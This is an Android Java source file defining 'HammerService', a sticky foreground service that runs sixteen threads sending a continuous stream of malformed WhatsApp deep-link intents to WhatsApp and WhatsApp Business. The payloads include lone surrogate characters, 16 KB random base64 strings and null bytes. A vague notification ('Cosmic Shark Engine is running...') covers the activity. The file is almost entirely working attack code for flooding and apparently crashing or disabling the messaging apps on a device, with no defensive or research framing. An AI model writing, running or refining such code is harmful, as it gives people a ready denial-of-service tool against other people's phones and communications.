package com.stark.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;

import java.util.Random;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;

public class HammerService extends Service {
    private static final String CH_ID = "stark_ch";
    private static final int NOTIF_ID = 777;
    private static final String WA_PKG = "com.whatsapp";
    private static final String WAB_PKG = "com.whatsapp.w4b";

    private final AtomicBoolean isRunning = new AtomicBoolean(false);
    private ExecutorService pool;
    private final Random rand = new Random();

    @Override
    public void onCreate() {
        super.onCreate();
        pool = Executors.newFixedThreadPool(16);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CH_ID, "Stark Core", NotificationManager.IMPORTANCE_MIN);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notif = new Notification.Builder(this, CH_ID)
                .setContentTitle("Stark Active")
                .setContentText("Cosmic Shark Engine is running...")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
        startForeground(NOTIF_ID, notif);

        if (isRunning.compareAndSet(false, true)) {
            for (int i = 0; i < 16; i++) {
                pool.submit(this::flood);
            }
        }
        return START_STICKY;
    }

    private void flood() {
        while (isRunning.get()) {
            try {
                String payload = generateMalformedPayload();
                for (String pkg : new String[]{WA_PKG, WAB_PKG}) {
                    Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse("whatsapp://" + payload));
                    i.setPackage(pkg);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_NO_HISTORY | Intent.FLAG_ACTIVITY_MULTIPLE_TASK | Intent.FLAG_ACTIVITY_EXCLUDE_FROM_RECENTS);
                    try { startActivity(i); } catch (Exception ignored) {}
                }
                Thread.sleep(30 + rand.nextInt(30));
            } catch (Exception e) {
                try { Thread.sleep(1000); } catch (InterruptedException ignored) {}
            }
        }
    }

    private String generateMalformedPayload() {
        if (rand.nextInt(100) < 50) {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < 512; i++) sb.append((char) (0xD800 + rand.nextInt(0x07FF)));
            return "send?text=" + sb.toString();
        }
        
        byte[] b = new byte[16384];
        rand.nextBytes(b);
        String b64 = Base64.encodeToString(b, Base64.NO_WRAP | Base64.URL_SAFE);

        String[] bases = {
            "send?text=" + b64,
            "chat?jid=" + b64 + "@s.whatsapp.net",
            "call?phone=%00" + rand.nextInt(99999)
        };
        return bases[rand.nextInt(bases.length)];
    }

    @Override
    public void onDestroy() {
        isRunning.set(false);
        if (pool != null) pool.shutdownNow();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
